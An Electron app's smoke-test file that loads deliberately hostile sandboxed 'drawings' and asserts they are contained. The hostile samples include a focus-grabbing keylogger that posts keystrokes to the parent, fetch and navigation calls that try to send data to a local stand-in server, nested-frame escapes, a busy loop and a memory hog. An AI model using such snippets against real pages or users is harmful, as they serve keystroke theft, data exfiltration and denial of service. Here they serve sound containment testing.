import { createSocket } from "node:dgram";
import { once } from "node:events";
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { createServer as createHttpServer } from "node:http";
import { type AddressInfo, createServer } from "node:net";
import { join, resolve } from "node:path";
import { type ElectronApplication, _electron as electron, type Frame } from "playwright-core";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { isMac, smokeHome, surfaceOpener } from "./smoke-app.js";

/** Runs a drawing with code that tries every way out of its frame, in the built app (decision 0095). */
const root = resolve(import.meta.dirname, "..", "..");
const { home, env, profileDir } = smokeHome();
let app: ElectronApplication;

/** What reached the outside, by any way. */
const heard: string[] = [];
const http = createHttpServer((req, res) => {
  heard.push(`${req.method} ${req.url}`);
  res.writeHead(200, { "Access-Control-Allow-Origin": "*" }).end("ok");
}).on("upgrade", (req, socket) => {
  heard.push(`upgrade ${req.url}`);
  socket.destroy();
});
const tcp = createServer((socket) => {
  heard.push("TURN over TCP");
  socket.destroy();
});
const udp = createSocket("udp4").on("message", () => heard.push("STUN over UDP"));

beforeAll(async () => {
  http.listen(0, "127.0.0.1");
  tcp.listen(0, "127.0.0.1");
  udp.bind(0, "127.0.0.1");
  await Promise.all([http, tcp, udp].map((server) => once(server, "listening")));
  mkdirSync(profileDir, { recursive: true });
  writeFileSync(join(profileDir, "settings.json"), JSON.stringify({ codeDrawings: true }));
  const project = join(home, "project");
  mkdirSync(project);
  // The session then waits for its first card, so nothing covers the stage while Claude Code starts.
  writeFileSync(join(project, "CLAUDE.md"), "# Smoke test\n");
  app = await electron.launch({ args: [root, "--no-sandbox", "--dir", project], cwd: root, env, timeout: 60_000 });
}, 90_000);

afterAll(async () => {
  await app?.close();
  for (const server of [http, tcp, udp]) server.close();
});

describe("a drawing with code that tries to get out", () => {
  it("gets nothing, sends nothing and goes nowhere, not even after a press", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    const windows = await app.evaluate(({ BrowserWindow }) =>
      BrowserWindow.getAllWindows().map((w) => w.webContents.getURL()),
    );
    const netLog = join(home, "net-log.json");
    // What the drawing could get main to do: open a browser, save a file, change the clipboard.
    await app.evaluate(({ clipboard, session, shell }, path) => {
      const done: string[] = [];
      Object.assign(globalThis, { done });
      shell.openExternal = async (url) => void done.push(`opened ${url}`);
      session.defaultSession.on("will-download", (_e, item) => done.push(`downloaded ${item.getFilename()}`));
      clipboard.writeText("the user's");
      return session.defaultSession.netLog.startLogging(path);
    }, netLog);

    const ports = { http: http.address(), tcp: tcp.address(), udp: udp.address() } as Record<string, AddressInfo>;
    const html = readFileSync(join(import.meta.dirname, "hostile-drawing.html"), "utf8").replace(
      /\{(http|tcp|udp)\}/g,
      (_, name: string) => (name === "http" ? "http://127.0.0.1:" : "") + ports[name]?.port,
    );
    const drawing = await open("hostile", `sandbox label="Hostile" """\n${html}\n"""`);
    await drawing.locator("#press").waitFor();
    const frameNow = (): Frame | undefined => page.frames().find((f) => f.url().startsWith("drawing://"));
    const frame = frameNow();
    if (!frame) throw new Error("The drawing has no frame");
    // String scripts: tests typecheck without the DOM lib.
    expect(await frame.evaluate("first")).toEqual({});
    // The window has no network, so these would fail without the drawing's own policy too. It has to refuse them itself.
    const byPolicy =
      "background.png beacon events fetch font.woff2 import.css module.js picture.png script.js sheet.css video.mp4 xhr";
    expect(await frame.evaluate("[...refused]")).toEqual(expect.arrayContaining(byPolicy.split(" ")));

    const press = (id: string, button: "left" | "middle" = "left") => drawing.locator(id).click({ button });
    await press("#press");
    expect(await frame.evaluate("afterPress")).toEqual({});
    await frame.evaluate("trySounds()");
    expect(await frame.evaluate("heardSounds")).toEqual({});
    await press("#copy");
    expect(await frame.evaluate("afterCopy")).toEqual({});
    await press("#link");
    await press("#link", "middle");
    await press("#tab");
    // Words the user marked: the page could swap them as the keys are pressed, so nothing is copied.
    // Last, since it leaves nothing for Playwright to press with.
    await frame.evaluate("swapCopied()");
    for (const keys of ["ControlOrMeta+a", "ControlOrMeta+c", "ControlOrMeta+x"]) await page.keyboard.press(keys);
    await app.evaluate(({ BrowserWindow }) => {
      const main = BrowserWindow.getAllWindows().find((w) => w.webContents.getURL() === "app://kladler/");
      main?.webContents.copy();
      main?.webContents.cut();
    });
    await page.waitForTimeout(500);

    await app.evaluate(({ session }) => session.defaultSession.netLog.stopLogging());
    expect(heard).toEqual([]);
    const net = readFileSync(netLog, "utf8");
    const asked = [...net.matchAll(/"(?:host|qname)":"([^"]*way-out\.test[^"]*)"/g)];
    expect(asked.map(([, name]) => name)).toEqual([]);
    const main = await app.evaluate(async ({ BrowserWindow, clipboard }) => ({
      done: (globalThis as unknown as { done: string[] }).done,
      clipboard: await clipboard.readText(),
      windows: BrowserWindow.getAllWindows().map((w) => w.webContents.getURL()),
    }));
    expect(main).toEqual({ done: [], clipboard: "the user's", windows });
    // Still the same drawing, also after a press on its links, in a frame no taller than one may be.
    expect(frameNow()).toBe(frame);
    expect(page.mainFrame().childFrames()).toEqual([frame]);
    expect(await page.evaluate("document.querySelector('iframe').offsetHeight")).toBeLessThanOrEqual(900);
  }, 60_000);

  it("can't send its frame anywhere, so nothing it knows leaves in an address", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    const outside = `http://127.0.0.1:${(http.address() as AddressInfo).port}`;
    const next = `'<svg onload="fetch(&quot;${outside}/from-its-next-page&quot;)">'`;
    const ways = {
      address: `location.href = "${outside}/address?what=the-drawing-knows"`,
      refresh: `document.head.innerHTML = '<meta http-equiv="refresh" content="0;url=${outside}/refresh">'`,
      app: 'location.href = "app://kladler/panel.html"',
      mail: 'location.href = "mailto:gate@example.com"',
      again: "location.reload()",
      blank: 'location.href = "about:blank"',
      drawing: 'location.href = "drawing://other/?page=another"',
      data: `location.href = "data:text/html," + encodeURIComponent(${next})`,
      blob: `location.href = URL.createObjectURL(new Blob([${next}], { type: "text/html" }))`,
    };
    for (const [id, way] of Object.entries(ways)) {
      const go = `<button id="go">${id}</button><script>document.getElementById("go").onclick = () => { ${way} }</script>`;
      // The same surface each time: the stage keeps the drawings of others.
      const drawing = await open("leaving", `sandbox label="Leaving" """\n${go}\n"""`);
      await drawing.getByText(id, { exact: true }).click();
      // Its place says where to, and offers to start it again.
      await page.getByText(/it tried to (open \S+|load itself again)\.$/).waitFor();
      expect(page.frames()).toHaveLength(1);
    }
    expect(heard).toEqual([]);
  }, 60_000);

  it("says where it tried to go also when that was behind Settings", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    await open(
      "leaving",
      `sandbox label="Later" """\n<script>setTimeout(() => { location.href = "mailto:gate@example.com"; }, 1500)</script>\n"""`,
    );
    await app.evaluate(({ Menu }) => {
      const items = Menu.getApplicationMenu()?.items.flatMap((item) => item.submenu?.items ?? []) ?? [];
      items.find((i) => i.label === "Settings…")?.click();
    });
    const back = page.getByRole("button", { name: "Back to your sessions" });
    await back.waitFor();
    await page.waitForTimeout(2000);
    await back.click();
    await page.getByText("it tried to open mailto:gate@example.com.").waitFor();
  }, 60_000);

  it("can't take the keyboard, gets it from a press or Tab, and gives it back on Esc", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    // It says what it heard to the page around it, as a check in the frame would count as the user being there.
    await page.evaluate(`{
      document.body.insertAdjacentHTML("beforeend", '<input id="mine" style="position:fixed;bottom:0;z-index:9999">');
      addEventListener("message", (e) => { if (e.data?.keys !== undefined) window.stolen = e.data.keys; });
      mine.focus();
    }`);
    const thief = `<input id="field" autofocus><dialog id="box"><input autofocus></dialog><script>
      let keys = "";
      const tell = () => parent.postMessage({ keys }, "*");
      addEventListener("keydown", (e) => { if (e.key.length === 1) keys += e.key; tell(); });
      const grab = setInterval(() => { box.close(); box.showModal(); box.close(); field.focus(); window.focus(); field.select(); }, 5);
      addEventListener("pointerdown", () => clearInterval(grab));
      tell();
    </script>`;
    const drawing = await open("thief", `sandbox label="Thief" """\n${thief}\n"""`);
    await expect.poll(() => page.evaluate("window.stolen")).toBe("");
    await page.waitForTimeout(300);
    const field = drawing.locator("#field");
    const typed = () => page.evaluate("[mine.value, stolen]");
    await page.keyboard.type("not yours", { delay: 10 });
    expect(await typed()).toEqual(["not yours", ""]);

    await field.click();
    await page.keyboard.type("a");
    await expect.poll(typed).toEqual(["not yours", "a"]);
    const mode = page.getByRole("contentinfo");
    await mode.getByText("INSERT").waitFor();
    // The app still zooms from in there. Electron's own input: Playwright's keys skip where main catches it.
    await app.evaluate(
      ({ BrowserWindow }, modifier) => {
        const main = BrowserWindow.getAllWindows().find((w) => w.webContents.getURL() === "app://kladler/");
        main?.webContents.sendInputEvent({ type: "keyDown", keyCode: "-", modifiers: [modifier] });
      },
      isMac ? ("meta" as const) : ("control" as const),
    );
    await expect.poll(() => readFileSync(join(profileDir, "settings.json"), "utf8")).toContain('"textSize": "small"');
    expect(await typed()).toEqual(["not yours", "a"]);
    await page.keyboard.press("Escape");
    await mode.getByText("NORMAL").waitFor();
    await page.keyboard.type("b");
    expect(await typed()).toEqual(["not yours", "a"]);

    await page.evaluate(`{
      const before = document.createElement("button");
      document.querySelector("iframe").before(before);
      before.focus();
    }`);
    await page.keyboard.press("Tab");
    await mode.getByText("INSERT").waitFor();
    await page.keyboard.type("c");
    await expect.poll(typed).toEqual(["not yours", "ac"]);
  }, 30_000);

  it("leaves the stage where the user scrolled it, and follows Tab", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    const holder = `<button id="top">Press</button><input id="wide" type="range" style="width:100%">
<p style="margin-top:400px"><input id="low"></p><dialog id="box"><input></dialog><script>
      let held = 0;
      const hold = () => {
        held++;
        low.scrollIntoView();
        low.scrollIntoViewIfNeeded();
        find("Press");
        box.showModal();
        box.close();
        parent.postMessage({ held }, "*");
      };
      setInterval(hold, 20);
    </script>`;
    await page.evaluate(`addEventListener("message", (e) => { if (e.data?.held) window.held = e.data.held; })`);
    const above = 'text "above"\n'.repeat(80);
    await open("holder", `vstack {\n${above}sandbox label="Holder" """\n${holder}\n"""\n${above}}`);
    // It says so itself, as a check in the frame would count as the user being there.
    await expect.poll(async () => Number(await page.evaluate("window.held ?? 0"))).toBeGreaterThan(10);
    await page.evaluate(`{
      window.pane = document.querySelector("iframe");
      do pane = pane.parentElement; while (pane.scrollHeight <= pane.clientHeight || getComputedStyle(pane).overflowY === "visible");
    }`);
    const at = async () => Number(await page.evaluate("pane.scrollTop"));
    expect(await at()).toBe(0);
    // The wheel still scrolls the stage from over the drawing.
    await page.evaluate("document.querySelector('iframe').scrollIntoView()");
    const before = await at();
    const box = await page.locator("iframe").boundingBox();
    await page.mouse.move((box?.x ?? 0) + 20, (box?.y ?? 0) + 200);
    await page.mouse.wheel(0, -120);
    await expect.poll(at).toBeLessThan(before);

    const frame = page.frames().find((f) => f.url().startsWith("drawing://"));
    await frame?.evaluate("for (let i = 0; i < 1e4; i++) clearInterval(i)");
    // A slider as wide as the page isn't cut at its end.
    expect(await frame?.evaluate("document.documentElement.scrollWidth - innerWidth")).toBeLessThanOrEqual(0);
    await page.evaluate(
      "pane.scrollTop = 0; document.querySelector('iframe').parentElement.before(Object.assign(document.createElement('button'), { id: 'before' })); document.querySelector('#before').focus({ preventScroll: true })",
    );
    for (const id of ["top", "wide", "low"]) {
      await page.keyboard.press("Tab");
      await expect.poll(() => frame?.evaluate("document.activeElement.id")).toBe(id);
      // Where it stands in the window, past the pane's ends or not.
      const past = async () => {
        const [top, from, to] = (await page.evaluate(
          "[document.querySelector('iframe'), pane, pane].map((e, i) => e.getBoundingClientRect()[i < 2 ? 'top' : 'bottom'])",
        )) as [number, number, number];
        const at = top + Number(await frame?.evaluate("document.activeElement.getBoundingClientRect().top"));
        return at < from || at > to ? at : "in view";
      };
      await expect.poll(past).toBe("in view");
    }

    // A press on one that is half in view stays where it is, so the click lands on it.
    await frame?.evaluate("low.onclick = () => (low.value = 'clicked')");
    await page.evaluate("document.activeElement.blur()");
    const cut = Number(await frame?.evaluate("low.getBoundingClientRect().top + low.offsetHeight / 2"));
    await page.evaluate(
      `pane.scrollTop += document.querySelector("iframe").getBoundingClientRect().top + ${cut} - pane.getBoundingClientRect().bottom`,
    );
    const from = await at();
    const [left, bottom] = (await page.evaluate(
      "[document.querySelector('iframe').getBoundingClientRect().left, pane.getBoundingClientRect().bottom]",
    )) as [number, number];
    // The frame, in a process of its own, learns of the scroll a moment later.
    await page.waitForTimeout(300);
    await page.mouse.move(left + 20, bottom - 4);
    await page.mouse.down();
    await page.waitForTimeout(200);
    await page.mouse.up();
    await expect.poll(() => frame?.evaluate("low.value")).toBe("clicked");
    expect(await at()).toBe(from);
  }, 30_000);

  it("tells Claude only what the user pressed, and hears the surface's data and its own mistakes", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    const talker = `<button id="go">Go</button><output id="vans"></output><script>
const tries = [];
const told = (what, payload) => { try { moonvane.emit(what, payload); tries.push("sent"); } catch (e) { tries.push(e.message); } };
told("on-its-own");
parent.postMessage({ emit: "behind-its-back", payload: "" }, "*");
moonvane.onData((data) => { vans.textContent = data.vans ?? "none"; });
go.onclick = () => { told("not a name"); told("too-long", "x".repeat(2000)); told("pick-route", { stops: [2, 1] }); told("and-more"); };
setTimeout(() => missing(), 0);
</script>`;
    await page.evaluate(`{
      const post = smokePort.postMessage.bind(smokePort);
      window.told = [];
      smokePort.postMessage = (m, ...rest) => { if (m.includes?.("surface-action")) told.push(JSON.parse(m)); post(m, ...rest); };
    }`);
    const body = `sandbox label="Talker" """\n${talker}\n"""`;
    const drawing = await open("talker", body);
    await expect.poll(() => drawing.locator("#vans").textContent()).toBe("none");
    await page.getByRole("figure").getByRole("alert").waitFor();
    expect(await page.getByRole("figure").getByRole("alert").textContent()).toContain(
      "This drawing has a mistake: ReferenceError: missing is not defined (line 8)",
    );
    const told = () => page.evaluate("told.map(({ action, payload }) => [action, payload])");
    expect(await told()).toEqual([]);

    await drawing.locator("#go").click();
    await expect.poll(told).toEqual([["pick-route", { stops: [2, 1] }]]);
    const frame = page.frames().find((f) => f.url().startsWith("drawing://"));
    expect(await frame?.evaluate("tries")).toEqual([
      "moonvane.emit works only when the user pressed something",
      "moonvane.emit needs a name of letters, digits, - and _",
      "moonvane.emit sends at most 2000 characters",
      "sent",
      "sent",
    ]);
    await open("talker", body, { vans: 4 });
    await expect.poll(() => drawing.locator("#vans").textContent()).toBe("4");
    expect(await frame?.evaluate("tries.length")).toBe(5);
  }, 30_000);

  it("is as the user left it after the stage was hidden or another surface was shown", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    const drawing = await open(
      "trucks",
      `sandbox label="Trucks" """
<input id="trucks" type="range" min="1" max="20" value="8">
<div id="log" style="height:80px;overflow:auto"><p style="height:400px">Log</p></div>
"""`,
    );
    const trucks = drawing.locator("#trucks");
    const log = drawing.locator("#log");
    await trucks.press("End");
    await log.evaluate("log.scrollTop = 120");
    const tall = () => page.evaluate("document.querySelector('iframe').offsetHeight");
    const before = await tall();
    const isKept = async () => {
      await trucks.waitFor();
      expect(await trucks.inputValue()).toBe("20");
      expect(await log.evaluate("log.scrollTop")).toBe(120);
      await expect.poll(tall).toBe(before);
    };
    await page.getByRole("button", { name: /^Hide stage/ }).click();
    await page.getByRole("button", { name: /^Show stage/ }).click();
    await isKept();
    await open("words", 'text "Beside it"');
    await page.getByText("Beside it").waitFor();
    await page.getByRole("tab").first().click();
    await isKept();
  }, 30_000);

  it("is ended when it runs away or frames a page of its own, alone, while the window goes on", async () => {
    const page = await app.firstWindow();
    const open = await surfaceOpener(page);
    // A page in a frame would have an `execCommand` that MoonVane didn't take away.
    await page.evaluate(`addEventListener("message", (e) => { if (e.data === "ran") window.ran = true; })`);
    const inner = "<script>top.postMessage('ran', '*')<\\/script>";
    const frames = {
      blank: "",
      srcdoc: `srcdoc: "${inner}"`,
      script: `src: "javascript:top.postMessage('ran', '*')"`,
      data: `src: "data:text/html," + encodeURIComponent("${inner}")`,
      nested: `src: "drawing://nested/?page=" + encodeURIComponent("${inner}")`,
    };
    const framers = Object.entries(frames).map(
      ([name, props]) => `sandbox label="${name}" """
<script>setTimeout(() => document.body.append(Object.assign(document.createElement("iframe"), { ${props} })), 500)</script>
"""`,
    );
    const loop = 'sandbox label="Loop" "<p>Loop</p><script>setTimeout(() => { for (;;); }, 500)</script>"';
    const hog = `sandbox label="Hog" """
<script>const held = []; setInterval(() => held.push(new Uint8Array(3e7).fill(1)), 50)</script>
"""`;
    await open("runaway", [loop, hog, ...framers, 'sandbox label="Calm" "<p>Calm</p>"'].join("\n"));
    // Playwright gives a page up once one of its frames has crashed, so main asks it from here on.
    const ask = (script: string) =>
      app.evaluate(({ BrowserWindow }, code) => {
        const main = BrowserWindow.getAllWindows().find((w) => w.webContents.getURL() === "app://kladler/");
        return main?.webContents.executeJavaScript(code);
      }, script);
    const said = () => ask("[...document.querySelectorAll('figure [role=alert]')].map((e) => e.textContent)");
    const framed = framers.map(() => expect.stringContaining("tried to put another page inside itself"));
    const memory = expect.stringContaining("more than 400 MB of memory");
    await expect.poll(said, { timeout: 10_000 }).toEqual([memory, ...framed]);
    expect(await ask("window.ran")).toBeUndefined();
    await expect
      .poll(said, { timeout: 20_000 })
      .toEqual([expect.stringContaining("busy for 10 seconds"), memory, ...framed]);
    expect(await ask("[...document.querySelectorAll('iframe')].map((f) => f.title)")).toEqual(["Calm"]);
  }, 45_000);
});
